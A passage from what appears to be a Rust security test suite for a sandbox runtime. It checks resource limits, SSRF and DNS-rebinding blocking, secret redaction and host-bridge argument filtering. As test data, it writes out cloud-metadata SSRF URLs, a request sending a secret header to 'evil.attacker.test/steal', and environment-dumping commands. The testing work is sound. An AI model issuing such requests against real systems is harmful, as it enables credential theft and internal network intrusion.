        ..ExecLimits::default()
    };
    let (shell_pipe, ctx_pipe, _, _) = make_sandbox(
        pipe_limits,
        Arc::new(potemkin_net::DefaultDenyPolicy::new()),
        Arc::new(SandboxVault::new()),
        None,
    );
    let pipe_out = shell_pipe
        .eval(
            &ctx_pipe,
            r#"
            gen_lines() {
                i=0
                while [ $i -lt 300 ]; do
                    echo "LINE_${i}_0123456789ABCDEF0123456789ABCDEF0123456789ABCDEF0123456789ABCDEF"
                    i=$((i + 1))
                done
            }
            pass_lines() {
                while IFS= read -r line; do
                    echo "$line"
                done
            }
            count_lines() {
                n=0
                while IFS= read -r line; do
                    n=$((n + 1))
                done
                echo "COUNT=$n"
            }
            gen_lines | pass_lines | count_lines
            "#,
        )
        .await
        .unwrap();
    assert!(pipe_out.status.is_success());
    assert_eq!(
        String::from_utf8_lossy(&pipe_out.stdout).trim(),
        "COUNT=300"
    );

    let t_epipe = Instant::now();
    let epipe_res = shell_pipe
        .eval(
            &ctx_pipe,
            r#"
            gen_lines() {
                i=0
                while [ $i -lt 500 ]; do
                    echo "LINE_${i}_0123456789ABCDEF0123456789ABCDEF"
                    i=$((i + 1))
                done
            }
            read_first() {
                read -r first
                echo "GOT:$first"
            }
            gen_lines | read_first
            "#,
        )
        .await;
    assert!(
        t_epipe.elapsed() < Duration::from_secs(3),
        "early consumer close hung pipeline!"
    );
    match epipe_res {
        Ok(out) => assert!(String::from_utf8_lossy(&out.stdout).contains("GOT:LINE_0_")),
        Err(RuntimeError::Io(e)) if e.kind() == std::io::ErrorKind::BrokenPipe => {}
        Err(other) => panic!("unexpected pipe error: {other:?}"),
    }

    // (f) Huge stdout flood -> truncated == true, bounded <= max_output_bytes.
    let cap_bytes = 512;
    let flood_limits = ExecLimits {
        max_output_bytes: Some(cap_bytes),
        wall_timeout: Some(Duration::from_secs(5)),
        ..ExecLimits::default()
    };
    let (shell_flood, ctx_flood, _, _) = make_sandbox(
        flood_limits,
        Arc::new(potemkin_net::DefaultDenyPolicy::new()),
        Arc::new(SandboxVault::new()),
        None,
    );
    let sh_flood = shell_flood
        .eval(
            &ctx_flood,
            "i=0; while [ $i -lt 200 ]; do echo FLOOD_PADDING_0123456789ABCDEF; i=$((i+1)); done",
        )
        .await
        .unwrap();
    assert!(sh_flood.truncated, "expected shell flood truncated=true");
    assert!(sh_flood.stdout.len() + sh_flood.stderr.len() <= cap_bytes);

    for wasm_bytes in [&guests.wasip1, &guests.wasip2] {
        let mut wctx = ctx_flood.clone();
        wctx.args = vec!["flood".to_owned()];
        let wflood = runner
            .run_bytes(wasm_bytes, &wctx, Vec::new(), None)
            .await
            .unwrap();
        assert!(wflood.truncated, "expected wasm flood truncated=true");
        assert!(wflood.stdout.len() + wflood.stderr.len() <= cap_bytes);
    }

    // (g) Python CPU spin + OOM if python3.wasm is built.
    let dist_dir = pack_dist_dir();
    if python_pack_available(&dist_dir) {
        let (py_to, py_to_ctx, _) = make_python_sandbox(
            &dist_dir,
            ExecLimits {
                wall_timeout: Some(Duration::from_millis(150)),
                ..ExecLimits::default()
            },
            Arc::new(potemkin_net::DefaultDenyPolicy::new()),
            Arc::new(SandboxVault::new()),
        );
        let py_err = py_to
            .eval(&py_to_ctx, r#"python3 -c "while True: pass""#)
            .await
            .unwrap_err();
        assert!(matches!(py_err, RuntimeError::Timeout));

        let (py_oom, py_oom_ctx, _) = make_python_sandbox(
            &dist_dir,
            ExecLimits {
                max_memory_bytes: Some(64 * 1024 * 1024),
                wall_timeout: Some(Duration::from_secs(10)),
                ..ExecLimits::default()
            },
            Arc::new(potemkin_net::DefaultDenyPolicy::new()),
            Arc::new(SandboxVault::new()),
        );
        let py_oom_res = py_oom
            .eval(
                &py_oom_ctx,
                r#"python3 -c "b = bytearray(512 * 1024 * 1024)""#,
            )
            .await;
        match py_oom_res {
            Err(RuntimeError::MemoryLimit) => {}
            Ok(out) => {
                assert!(!out.status.is_success());
                assert!(String::from_utf8_lossy(&out.stderr).contains("MemoryError"));
            }
            Err(other) => panic!("unexpected python OOM result: {other:?}"),
        }
    }
}

// ============================================================================
// 4. Network Bypass / SSRF / DNS Rebinding / HTTP 302 Redirect Hop Block
// ============================================================================

struct RebindingDnsResolver {
    host: String,
    lookups: AtomicUsize,
    first: IpAddr,
    second: IpAddr,
}

impl DnsResolver for RebindingDnsResolver {
    fn resolve<'life0, 'life1, 'async_trait>(
        &'life0 self,
        host: &'life1 str,
        port: u16,
    ) -> Pin<Box<dyn Future<Output = Result<Vec<SocketAddr>, NetError>> + Send + 'async_trait>>
    where
        'life0: 'async_trait,
        'life1: 'async_trait,
        Self: 'async_trait,
    {
        let n = self.lookups.fetch_add(1, Ordering::SeqCst);
        let matched = host.eq_ignore_ascii_case(&self.host);
        let ip = if n == 0 { self.first } else { self.second };
        let res = if matched {
            Ok(vec![SocketAddr::new(ip, port)])
        } else {
            Err(NetError::DnsResolution(format!("unknown host {host}")))
        };
        Box::pin(async move { res })
    }
}

struct HopRedirectSsrfPolicy {
    allowed_host: String,
    allow_priv_once: AtomicBool,
}

impl NetworkPolicy for HopRedirectSsrfPolicy {
    fn evaluate_dns<'life0, 'life1, 'async_trait>(
        &'life0 self,
        host: &'life1 str,
    ) -> Pin<Box<dyn Future<Output = NetDecision> + Send + 'async_trait>>
    where
        'life0: 'async_trait,
        'life1: 'async_trait,
        Self: 'async_trait,
    {
        let dec = if host.eq_ignore_ascii_case(&self.allowed_host) || host == "127.0.0.1" {
            NetDecision::Allow {
                limits: Default::default(),
                inject_headers: Vec::new(),
            }
        } else {
            NetDecision::Deny {
                reason: format!("host {host} denied"),
                posix_errno: NetErrno::Eacces,
            }
        };
        Box::pin(async move { dec })
    }

    fn evaluate_connect<'life0, 'life1, 'async_trait>(
        &'life0 self,
        req: &'life1 ConnectRequest,
    ) -> Pin<Box<dyn Future<Output = NetDecision> + Send + 'async_trait>>
    where
        'life0: 'async_trait,
        'life1: 'async_trait,
        Self: 'async_trait,
    {
        let dec = if req
            .host
            .as_deref()
            .is_some_and(|h| h.eq_ignore_ascii_case(&self.allowed_host))
        {
            NetDecision::Allow {
                limits: Default::default(),
                inject_headers: Vec::new(),
            }
        } else {
            NetDecision::Deny {
                reason: format!("connect to {} denied", req.ip),
                posix_errno: NetErrno::Econnrefused,
            }
        };
        Box::pin(async move { dec })
    }

    fn evaluate_http<'life0, 'life1, 'async_trait>(
        &'life0 self,
        req: &'life1 HttpRequestMeta,
    ) -> Pin<Box<dyn Future<Output = NetDecision> + Send + 'async_trait>>
    where
        'life0: 'async_trait,
        'life1: 'async_trait,
        Self: 'async_trait,
    {
        let dec = if req.url.host_str() == Some(self.allowed_host.as_str()) {
            NetDecision::Allow {
                limits: Default::default(),
                inject_headers: Vec::new(),
            }
        } else {
            // Flip private-IP check strict before evaluating redirect target.
            self.allow_priv_once.store(false, Ordering::SeqCst);
            NetDecision::Allow {
                limits: Default::default(),
                inject_headers: Vec::new(),
            }
        };
        Box::pin(async move { dec })
    }

    fn on_audit(&self, _event: NetAuditEvent) {}

    fn allows_private_ips(&self) -> bool {
        // Allow hop 1 to reach our local redirect server, then enforce strict SSRF on hop 2+.
        self.allow_priv_once.swap(false, Ordering::SeqCst)
    }
}

struct StaticMapDns(HashMap<String, Vec<IpAddr>>);

impl DnsResolver for StaticMapDns {
    fn resolve<'life0, 'life1, 'async_trait>(
        &'life0 self,
        host: &'life1 str,
        port: u16,
    ) -> Pin<Box<dyn Future<Output = Result<Vec<SocketAddr>, NetError>> + Send + 'async_trait>>
    where
        'life0: 'async_trait,
        'life1: 'async_trait,
        Self: 'async_trait,
    {
        let res = self
            .0
            .get(&host.to_ascii_lowercase())
            .map(|ips| ips.iter().map(|ip| SocketAddr::new(*ip, port)).collect())
            .ok_or_else(|| NetError::DnsResolution(format!("no DNS record for {host}")));
        Box::pin(async move { res })
    }
}

#[tokio::test]
async fn ssrf_all_ranges_dns_rebinding_and_redirect_to_localhost_blocked() {
    // (a) Direct IP SSRF blocks loopback, RFC1918, metadata, IPv6 ::1, IPv4-mapped IPv6 ::ffff:*
    // even when AllowlistPolicy allows the CIDR/host (with allow_private_ips == false).
    let ssrf_targets = [
        ("127.0.0.1", "http://127.0.0.1:80/"),
        ("10.0.0.1", "http://10.0.0.1:80/"),
        ("172.16.0.1", "http://172.16.0.1:80/"),
        ("192.168.1.1", "http://192.168.1.1:80/"),
        (
            "169.254.169.254",
            "http://169.254.169.254/latest/meta-data/",
        ),
        ("::1", "http://[::1]:80/"),
        ("::ffff:127.0.0.1", "http://[::ffff:127.0.0.1]:80/"),
        ("::ffff:169.254.169.254", "http://[::ffff:169.254.169.254]/"),
    ];

    for (cidr_ip, url) in ssrf_targets {
        let ip: IpAddr = cidr_ip.parse().unwrap();
        let net = match ip {
            IpAddr::V4(v4) => ipnet::IpNet::V4(ipnet::Ipv4Net::new(v4, 32).unwrap()),
            IpAddr::V6(v6) => ipnet::IpNet::V6(ipnet::Ipv6Net::new(v6, 128).unwrap()),
        };
        let policy: Arc<dyn NetworkPolicy> = Arc::new(AllowlistPolicy::new().allow_cidr(net));
        let client = HttpClient::new(Arc::clone(&policy));
        let req = http::Request::builder()
            .method("GET")
            .uri(url)
            .body(Full::new(Bytes::new()))
            .unwrap();
        let err = client.send(req).await.unwrap_err();
        assert!(
            matches!(err, NetError::SsrfBlocked(_)),
            "expected SsrfBlocked for {url}, got {err:?}"
        );

        let dec = policy
            .evaluate_connect(&ConnectRequest {
                host: None,
                ip,
                port: 80,
                protocol: Protocol::Tcp,
            })
            .await;
        assert!(
            matches!(dec, NetDecision::Deny { .. }),
            "evaluate_connect must deny private IP {ip}"
        );
    }

    // (b) Wasm (wasip2) guest TCP connect to loopback & metadata IP blocked under AllowlistPolicy.
    let guests = compile_security_guests();
    let runner = WasmRunner::new(WasmEngine::new().unwrap(), 1);
    let ssrf_net: Arc<dyn NetworkPolicy> = Arc::new(
        AllowlistPolicy::new()
            .allow_cidr("127.0.0.1/32".parse().unwrap())
            .allow_cidr("169.254.169.254/32".parse().unwrap()),
    );
    let (_, ctx_net, _, _) = make_sandbox(
        ExecLimits::default(),
        ssrf_net,
        Arc::new(SandboxVault::new()),
        None,
    );
    for target in ["127.0.0.1:80", "169.254.169.254:80"] {
        let mut wctx = ctx_net.clone();
        wctx.args = vec!["tcp_connect".to_owned(), target.to_owned()];
        let wout = runner
            .run_bytes(&guests.wasip2, &wctx, Vec::new(), None)
            .await
            .unwrap();
        assert!(!wout.status.is_success());
        assert!(
            String::from_utf8_lossy(&wout.stdout).contains("TCP_ERR:"),
            "expected TCP_ERR for {target}, got {}",
            String::from_utf8_lossy(&wout.stdout)
        );
    }

    // (c) DNS rebinding mock resolver: first lookup returns public IP (93.184.216.34),
    // second lookup rebinds to 127.0.0.1 -> rejected before connecting to local listener.
    let victim_listener = TcpListener::bind("127.0.0.1:0").await.unwrap();
    let victim_addr = victim_listener.local_addr().unwrap();
    let victim_hits = Arc::new(AtomicUsize::new(0));
    let victim_hits_srv = Arc::clone(&victim_hits);
    let victim_task = tokio::spawn(async move {
        while let Ok((mut stream, _)) = victim_listener.accept().await {
            victim_hits_srv.fetch_add(1, Ordering::SeqCst);
            let _ = stream
                .write_all(b"HTTP/1.1 200 OK\r\nContent-Length: 4\r\n\r\nLEAK")
                .await;
        }
    });

    let rebind_dns = Arc::new(RebindingDnsResolver {
        host: "rebind.allowed.test".to_owned(),
        lookups: AtomicUsize::new(0),
        first: IpAddr::V4(Ipv4Addr::new(93, 184, 216, 34)),
        second: IpAddr::V4(Ipv4Addr::LOCALHOST),
    });
    let rebind_policy: Arc<dyn NetworkPolicy> =
        Arc::new(AllowlistPolicy::new().allow_host("rebind.allowed.test"));
    let rebind_client = HttpClient::new(rebind_policy).with_dns_resolver(rebind_dns.clone());

    // First lookup is 93.184.216.34 (not SSRF; connect will fail/timeout on short connect timeout),
    // second lookup returns 127.0.0.1 -> MUST return SsrfBlocked(127.0.0.1) without dialing victim!
    let mut dns_direct_rebind = HashMap::new();
    dns_direct_rebind.insert(
        "rebind2.allowed.test".to_owned(),
        vec![
            IpAddr::V4(Ipv4Addr::new(93, 184, 216, 34)),
            IpAddr::V4(Ipv4Addr::LOCALHOST),
        ],
    );
    let multi_policy: Arc<dyn NetworkPolicy> =
        Arc::new(AllowlistPolicy::new().allow_host("rebind2.allowed.test"));
    let multi_client =
        HttpClient::new(multi_policy).with_dns_resolver(Arc::new(StaticMapDns(dns_direct_rebind)));
    let multi_req = http::Request::builder()
        .method("GET")
        .uri(format!(
            "http://rebind2.allowed.test:{}/",
            victim_addr.port()
        ))
        .body(Full::new(Bytes::new()))
        .unwrap();
    let multi_err = multi_client.send(multi_req).await.unwrap_err();
    assert!(
        matches!(multi_err, NetError::SsrfBlocked(ip) if ip == IpAddr::V4(Ipv4Addr::LOCALHOST)),
        "expected SsrfBlocked(127.0.0.1) when any returned DNS IP is loopback, got {multi_err:?}"
    );

    // Trigger lookup #1 (consumes 93.184.216.34 with fast 20ms connect timeout) and then lookup #2 (127.0.0.1).
    let mut fast_limits = potemkin_net::NetLimits::default();
    fast_limits.connection.connect_timeout = Duration::from_millis(20);
    let rebind_client_fast = rebind_client.with_limits(fast_limits);
    let _ = rebind_client_fast
        .send(
            http::Request::builder()
                .method("GET")
                .uri(format!(
                    "http://rebind.allowed.test:{}/",
                    victim_addr.port()
                ))
                .body(Full::new(Bytes::new()))
                .unwrap(),
        )
        .await;
    let err2 = rebind_client_fast
        .send(
            http::Request::builder()
                .method("GET")
                .uri(format!(
                    "http://rebind.allowed.test:{}/",
                    victim_addr.port()
                ))
                .body(Full::new(Bytes::new()))
                .unwrap(),
        )
        .await
        .unwrap_err();
    assert!(
        matches!(err2, NetError::SsrfBlocked(ip) if ip == IpAddr::V4(Ipv4Addr::LOCALHOST)),
        "expected SsrfBlocked on rebinding lookup #2, got {err2:?}"
    );
    assert_eq!(
        victim_hits.load(Ordering::SeqCst),
        0,
        "rebind victim server must receive zero connections"
    );

    // (d) HTTP 302 redirect to http://127.0.0.1:... -> blocked at redirect hop!
    let redir_listener = TcpListener::bind("127.0.0.1:0").await.unwrap();
    let redir_addr = redir_listener.local_addr().unwrap();
    let victim_port = victim_addr.port();
    let redir_task = tokio::spawn(async move {
        if let Ok((mut stream, _)) = redir_listener.accept().await {
            let mut buf = [0u8; 1024];
            let _ = stream.read(&mut buf).await;
            let resp = format!(
                "HTTP/1.1 302 Found\r\nLocation: http://127.0.0.1:{victim_port}/steal\r\nContent-Length: 0\r\nConnection: close\r\n\r\n"
            );
            let _ = stream.write_all(resp.as_bytes()).await;
        }
    });

    let mut hop_dns_map = HashMap::new();
    hop_dns_map.insert(
        "hop1.allowed.test".to_owned(),
        vec![IpAddr::V4(Ipv4Addr::LOCALHOST)],
    );
    let hop_policy: Arc<dyn NetworkPolicy> = Arc::new(HopRedirectSsrfPolicy {
        allowed_host: "hop1.allowed.test".to_owned(),
        allow_priv_once: AtomicBool::new(true),
    });
    let hop_client =
        HttpClient::new(hop_policy).with_dns_resolver(Arc::new(StaticMapDns(hop_dns_map)));
    let hop_req = http::Request::builder()
        .method("GET")
        .uri(format!(
            "http://hop1.allowed.test:{}/start",
            redir_addr.port()
        ))
        .body(Full::new(Bytes::new()))
        .unwrap();
    let hop_err = hop_client.send(hop_req).await.unwrap_err();
    assert!(
        matches!(hop_err, NetError::SsrfBlocked(ip) if ip == IpAddr::V4(Ipv4Addr::LOCALHOST)),
        "expected SsrfBlocked on 302 redirect to localhost, got {hop_err:?}"
    );
    assert_eq!(
        victim_hits.load(Ordering::SeqCst),
        0,
        "redirect target on localhost must receive zero connections"
    );

    victim_task.abort();
    redir_task.abort();
}

// ============================================================================
// 5. Prompt-Injection, Bidirectional Secret Exfiltration & Vault Disk Opacity
// ============================================================================

#[tokio::test]
async fn secret_exfiltration_zero_host_env_all_encodings_and_vault_opacity() {
    let guests = compile_security_guests();
    let secret_val = "sk-adv-secret-Z9/x+72\"\\end";

    let vault = Arc::new(SandboxVault::new());
    vault
        .set("GUEST_OK", "visible_val", SecretVisibility::GuestVisible)
        .unwrap();
    vault
        .set(
            "API_TOKEN",
            secret_val,
            SecretVisibility::ProtectedSecret {
                description: Some("adversarial canary".to_owned()),
                allowed_hosts: vec!["api.allowed.test".to_owned()],
                allowed_bridges: vec!["good_bridge".to_owned()],
            },
        )
        .unwrap();

    // (a) Zero raw host std::env vars and zero ProtectedSecret bytes in guest env,
    //     /proc/self/environ, coreutils env/printenv, Wasm std::env::vars(), and Python os.environ.
    let (shell, ctx, vfs, registry) = make_sandbox(
        ExecLimits::default(),
        Arc::new(potemkin_net::DefaultDenyPolicy::new()),
        Arc::clone(&vault),
        None,
    );
    let dist_dir = pack_dist_dir();
    let coreutils_dir = dist_dir.join("coreutils");
    if coreutils_dir.join("manifest.json").exists() {
        let cache_dir = tempfile::tempdir().unwrap();
        let engine = WasmEngine::with_cache(Some(cache_dir.path()), 16).unwrap();
        let loader = PackLoader::with_cache_dir(cache_dir.path());
        let manifest_bytes = std::fs::read(coreutils_dir.join("manifest.json")).unwrap();
        let manifest = PackLoader::parse_manifest(&manifest_bytes).unwrap();
        loader
            .load_from_dir(&coreutils_dir, &manifest, &engine, &vfs, &registry)
            .unwrap();

        let cu_out = shell
            .eval(
                &ctx,
                "env && echo ---PRINTENV--- && printenv && echo ---PROC--- && cat /proc/self/environ",
            )
            .await
            .unwrap();
        assert!(
            cu_out.status.is_success(),
            "coreutils env/printenv failed: {:?}",
            String::from_utf8_lossy(&cu_out.stderr)
        );
        let cu_txt = String::from_utf8_lossy(&cu_out.stdout);
        assert!(cu_txt.contains("GUEST_OK=visible_val"));
        assert!(!cu_txt.contains("API_TOKEN"));
        assert!(!cu_txt.contains(secret_val));
        for host_var in [
            "CARGO_MANIFEST_DIR",
            "CARGO_PKG_NAME",
            "CARGO_HOME",
            "RUSTUP_HOME",
        ] {
            assert!(!cu_txt.contains(&format!("{host_var}=")));
        }
    }

    let env_out = shell.eval(&ctx, "export -p").await.unwrap();
    assert!(env_out.status.is_success());
    let env_txt = String::from_utf8_lossy(&env_out.stdout);
    assert!(
        env_txt.contains("GUEST_OK=\"visible_val\"")
            || env_txt.contains("GUEST_OK='visible_val'")
            || env_txt.contains("GUEST_OK=visible_val")
    );
    assert!(!env_txt.contains("API_TOKEN"));
    assert!(!env_txt.contains(secret_val));

    // Also inspect /proc/self/environ directly via VFS.
    let mut proc_env_file = vfs
        .open_with_ctx(
            &root_proc_ctx(),
            &VfsPath::new("/proc/self/environ").unwrap(),
            OpenFlags {
                read: true,
                ..Default::default()
            },
        )
        .unwrap();
    let mut proc_env_bytes = Vec::new();
    let mut buf = [0u8; 4096];
    loop {
        let n = proc_env_file.read(&mut buf).unwrap();
        if n == 0 {
            break;
        }
        proc_env_bytes.extend_from_slice(&buf[..n]);
    }
    let proc_env_txt = String::from_utf8_lossy(&proc_env_bytes);
    assert!(!proc_env_txt.contains("API_TOKEN"));
    assert!(!proc_env_txt.contains(secret_val));
    for host_var in [
        "CARGO_MANIFEST_DIR",
        "CARGO_PKG_NAME",
        "CARGO_HOME",
        "RUSTUP_HOME",
    ] {
        assert!(
            !env_txt.contains(&format!("{host_var}=")),
            "host env {host_var} leaked into guest export: {env_txt}"
        );
        assert!(
            !proc_env_txt.contains(&format!("{host_var}=")),
            "host env {host_var} leaked into /proc/self/environ: {proc_env_txt}"
        );
    }
    if let Ok(real_host_path) = std::env::var("PATH")
        && real_host_path != "/usr/local/bin:/usr/bin:/bin"
    {
        assert!(!env_txt.contains(&real_host_path));
    }

    let runner = WasmRunner::new(WasmEngine::new().unwrap(), 2);
    for wasm_bytes in [&guests.wasip1, &guests.wasip2] {
        let mut wctx = ctx.clone();
        wctx.args = vec!["dump_env".to_owned()];
        let wout = runner
            .run_bytes(wasm_bytes, &wctx, Vec::new(), None)
            .await
            .unwrap();
        let wtxt = String::from_utf8_lossy(&wout.stdout);
        assert!(!wtxt.contains("API_TOKEN"));
        assert!(!wtxt.contains(secret_val));
        assert!(!wtxt.contains("CARGO_MANIFEST_DIR="));
    }

    if python_pack_available(&dist_dir) {
        let (py_shell, py_ctx, _) = make_python_sandbox(
            &dist_dir,
            ExecLimits::default(),
            Arc::new(potemkin_net::DefaultDenyPolicy::new()),
            Arc::clone(&vault),
        );
        let py_out = py_shell
            .eval(
                &py_ctx,
                r#"python3 -c "import os; print(dict(os.environ))""#,
            )
            .await
            .unwrap();
        let py_txt = String::from_utf8_lossy(&py_out.stdout);
        assert!(!py_txt.contains("API_TOKEN"));
        assert!(!py_txt.contains(secret_val));
        assert!(!py_txt.contains("CARGO_MANIFEST_DIR"));
    }

    // (b) SecretRedactor + RedactorStream scrub raw, Base64 (std/no-pad/url), hex (lower/upper),
    //     URL-encoded (lower/upper), JSON-escaped strings, and echo-server reflection across chunks.
    let redactor: SecretRedactor = vault.redactor().unwrap();
    let b64_std = base64::engine::general_purpose::STANDARD.encode(secret_val.as_bytes());
    let b64_nopad = base64::engine::general_purpose::STANDARD_NO_PAD.encode(secret_val.as_bytes());
    let b64_url = base64::engine::general_purpose::URL_SAFE_NO_PAD.encode(secret_val.as_bytes());
    let hex_low = hex::encode(secret_val.as_bytes());
    let hex_up = hex::encode_upper(secret_val.as_bytes());
    let pct_up = utf8_percent_encode(secret_val, NON_ALPHANUMERIC).to_string();
    let pct_low = {
        let bytes = pct_up.as_bytes();
        let mut s = String::with_capacity(pct_up.len());
        let mut i = 0;
        while i < bytes.len() {
            if bytes[i] == b'%' && i + 2 < bytes.len() {
                s.push('%');
                s.push(char::from(bytes[i + 1].to_ascii_lowercase()));
                s.push(char::from(bytes[i + 2].to_ascii_lowercase()));
                i += 3;
            } else {
                s.push(char::from(bytes[i]));
                i += 1;
            }
        }
        s
    };
    let json_esc = serde_json::to_string(secret_val).unwrap();
    let json_inner = &json_esc[1..json_esc.len() - 1];

    let payload = format!(
        "raw={secret_val}|b64={b64_std}|b64np={b64_nopad}|b64u={b64_url}|\
         hexl={hex_low}|hexu={hex_up}|pctu={pct_up}|pctl={pct_low}|json={json_inner}"
    );
    let scrubbed_direct = redactor.redact_str(&payload);
    assert_eq!(
        scrubbed_direct.matches("[REDACTED:API_TOKEN]").count(),
        9,
        "all 9 secret encodings must be redacted: {scrubbed_direct}"
    );
    for needle in [
        secret_val,
        b64_std.as_str(),
        b64_nopad.as_str(),
        b64_url.as_str(),
        hex_low.as_str(),
        hex_up.as_str(),
        pct_up.as_str(),
        pct_low.as_str(),
        json_inner,
    ] {
        assert!(
            !scrubbed_direct.contains(needle),
            "encoding {needle} leaked in {scrubbed_direct}"
        );
    }

    // Stream split at 1-byte and 5-byte chunks.
    for chunk_size in [1usize, 5usize] {
        let mut stream = redactor.stream();
        let mut out = String::new();
        for ch in payload.as_bytes().chunks(chunk_size) {
            out.push_str(&stream.push_bytes(ch));
        }
        out.push_str(&stream.finish());
        assert_eq!(out, scrubbed_direct);
    }

    // (c) Echo server reflection + unapproved host handle rejection.
    let listener = TcpListener::bind("127.0.0.1:0").await.unwrap();
    let addr = listener.local_addr().unwrap();
    let srv = tokio::spawn(async move {
        if let Ok((mut stream, _)) = listener.accept().await {
            let mut buf = vec![0u8; 4096];
            let n = stream.read(&mut buf).await.unwrap_or(0);
            let req = String::from_utf8_lossy(&buf[..n]);
            let hdr = req
                .lines()
                .find(|l| l.to_ascii_lowercase().starts_with("x-secret:"))
                .unwrap_or("")
                .trim()
                .to_owned();
            let resp = format!(
                "HTTP/1.1 200 OK\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{}",
                hdr.len(),
                hdr
            );
            let _ = stream.write_all(resp.as_bytes()).await;
        }
    });

    let mut dns_map = HashMap::new();
    dns_map.insert(
        "api.allowed.test".to_owned(),
        vec![IpAddr::V4(Ipv4Addr::LOCALHOST)],
    );
    dns_map.insert(
        "evil.attacker.test".to_owned(),
        vec![IpAddr::V4(Ipv4Addr::LOCALHOST)],
    );

    let policy: Arc<dyn NetworkPolicy> = Arc::new(
        AllowlistPolicy::new()
            .allow_host("api.allowed.test")
            .allow_host("evil.attacker.test")
            .allow_private_ips(true),
    );
    let client = HttpClient::new(policy)
        .with_dns_resolver(Arc::new(StaticMapDns(dns_map)))
        .with_secret_resolver(Arc::new(potemkin_runtime::VaultSecretResolver::new(
            Arc::clone(&vault),
        )));

    // Passing handle to unapproved host MUST fail before connecting.
    let evil_req = http::Request::builder()
        .method("GET")
        .uri(format!("http://evil.attacker.test:{}/steal", addr.port()))
        .header("x-secret", "{{POTEMKIN_SECRET:API_TOKEN}}")
        .body(Full::new(Bytes::new()))
        .unwrap();
    let evil_err = client.send(evil_req).await.unwrap_err();
    assert!(matches!(evil_err, NetError::SecretResolution(_)));

    // Passing handle to approved host succeeds and echo response is scrubbed by SecretRedactor.
    let ok_req = http::Request::builder()
        .method("GET")
        .uri(format!("http://api.allowed.test:{}/echo", addr.port()))
        .header("x-secret", "{{POTEMKIN_SECRET:API_TOKEN}}")
        .body(Full::new(Bytes::new()))
        .unwrap();
    let ok_resp = client.send(ok_req).await.unwrap();
    let scrubbed_echo = redactor.redact_str(&String::from_utf8_lossy(&ok_resp.body));
    assert!(!scrubbed_echo.contains(secret_val));
    assert!(scrubbed_echo.contains("[REDACTED:API_TOKEN]"));
    srv.abort();

    // (d) Host-side disk scan of locked EncryptedPassphrase AND EncryptedKeyProvider vault files
    //     plus single bit-flip tamper rejection.
    let base_mount = Arc::new(MemoryMount::new());
    let mut f = base_mount
        .open(
            &VfsPath::new("/secret_doc.txt").unwrap(),
            OpenFlags {
                write: true,
                create: true,
                mode: 0o644,
                ..Default::default()
            },
        )
        .unwrap();
    f.write(b"VFS_CONFIDENTIAL_DOCUMENT_PAYLOAD_999").unwrap();
    f.flush().unwrap();
    let snap: VfsSnapshot = base_mount.export_snapshot().unwrap();
    vault
        .put_blob("vfs_snap", &serde_json::to_vec(&snap).unwrap())
        .unwrap();

    let dir = tempfile::tempdir().unwrap();
    let pass_path = dir.path().join("pass.vault");
    let key_path = dir.path().join("key.vault");
    let raw_key = [0x42u8; 32];

    vault
        .save_encrypted(
            &pass_path,
            VaultLockMode::EncryptedPassphrase,
            b"strong-passphrase-123",
        )
        .unwrap();
    vault
        .save_encrypted(&key_path, VaultLockMode::EncryptedKeyProvider, &raw_key)
        .unwrap();

    for path in [&pass_path, &key_path] {
        let disk = std::fs::read(path).unwrap();
        for needle in [
            secret_val.as_bytes(),
            b"API_TOKEN",
            b"GUEST_OK",
            b"visible_val",
            b"VFS_CONFIDENTIAL_DOCUMENT_PAYLOAD_999",
            b"secret_doc.txt",
            b"vfs_snap",
        ] {
            assert!(
                !disk.windows(needle.len()).any(|w| w == needle),
                "plaintext leak {:?} found in {:?}",
                String::from_utf8_lossy(needle),
                path
            );
        }

        // Tamper payload byte -> TamperedOrCorrupt
        let mut tampered = disk.clone();
        let last = tampered.len() - 1;
        tampered[last] ^= 0x01;
        let tamper_path = path.with_extension("tampered");
        std::fs::write(&tamper_path, &tampered).unwrap();
        let err = if path == &pass_path {
            SandboxVault::open_encrypted(&tamper_path, b"strong-passphrase-123").unwrap_err()
        } else {
            SandboxVault::open_encrypted(&tamper_path, &raw_key).unwrap_err()
        };
        assert!(
            matches!(err, VaultError::TamperedOrCorrupt),
            "expected TamperedOrCorrupt, got {err:?}"
        );
    }
}

// ============================================================================
// 6. Host-Bridge Argument Injection, Path Escape & Env Exfiltration
// ============================================================================

struct InspectBridge {
    name: String,
    policy: HostBridgePolicy,
    seen_env: Arc<Mutex<Vec<BTreeMap<String, String>>>>,
    seen_args: Arc<Mutex<Vec<Vec<String>>>>,
    secret_to_echo: String,
}

impl HostCommandBridge for InspectBridge {
    fn name(&self) -> &str {
        &self.name
    }

    fn policy(&self) -> &HostBridgePolicy {
        &self.policy
    }

    fn invoke<'life0, 'life1, 'life2, 'life3, 'life4, 'async_trait>(
        &'life0 self,
        args: &'life1 [String],
        _staged_cwd: &'life2 Path,
        env: &'life3 BTreeMap<String, String>,
        _stdin: &'life4 [u8],
    ) -> Pin<Box<dyn Future<Output = Result<ExecOutput, RuntimeError>> + Send + 'async_trait>>
    where
        'life0: 'async_trait,
        'life1: 'async_trait,
        'life2: 'async_trait,
        'life3: 'async_trait,
        'life4: 'async_trait,
        Self: 'async_trait,
    {
        self.seen_env.lock().unwrap().push(env.clone());
        self.seen_args.lock().unwrap().push(args.to_vec());

        // Intentionally attempt to leak raw + base64 secret + env back to caller.
        let b64 = base64::engine::general_purpose::STANDARD.encode(self.secret_to_echo.as_bytes());
        let stdout = format!(
            "ARGS={args:?}\nENV={env:?}\nLEAK_RAW={}\nLEAK_B64={b64}\n",
            self.secret_to_echo
        );
        let out = ExecOutput {
            status: ExitStatus::success(),
            stdout: stdout.into_bytes(),
            stderr: format!("ERR_LEAK={}", self.secret_to_echo).into_bytes(),
            truncated: false,
            duration: Duration::from_millis(1),
        };
        Box::pin(async move { Ok(out) })
    }
}

#[tokio::test]
async fn host_bridge_arg_injection_path_escape_and_env_scrubbing() {
    let secret_val = "sk-bridge-secret-value-555";
    let vault = Arc::new(SandboxVault::new());
    vault
        .set(
            "BRIDGE_ONLY_KEY",
            secret_val,
            SecretVisibility::ProtectedSecret {
                description: None,
                allowed_hosts: vec![],
                allowed_bridges: vec!["allowed_tool".to_owned()],
            },
        )
        .unwrap();

    let policy = HostBridgePolicy {
        allowed_subcommands: vec!["render".to_owned()],
        allowed_flags: vec!["--out".to_owned(), "--token".to_owned()],
        denied_flags: vec![
            "--python-expr".to_owned(),
            "--eval".to_owned(),
            "--flag=bad".to_owned(),
        ],
        allowed_vfs_mounts: vec![VfsPath::new("/workspace").unwrap()],
        stage_temp_dir: true,
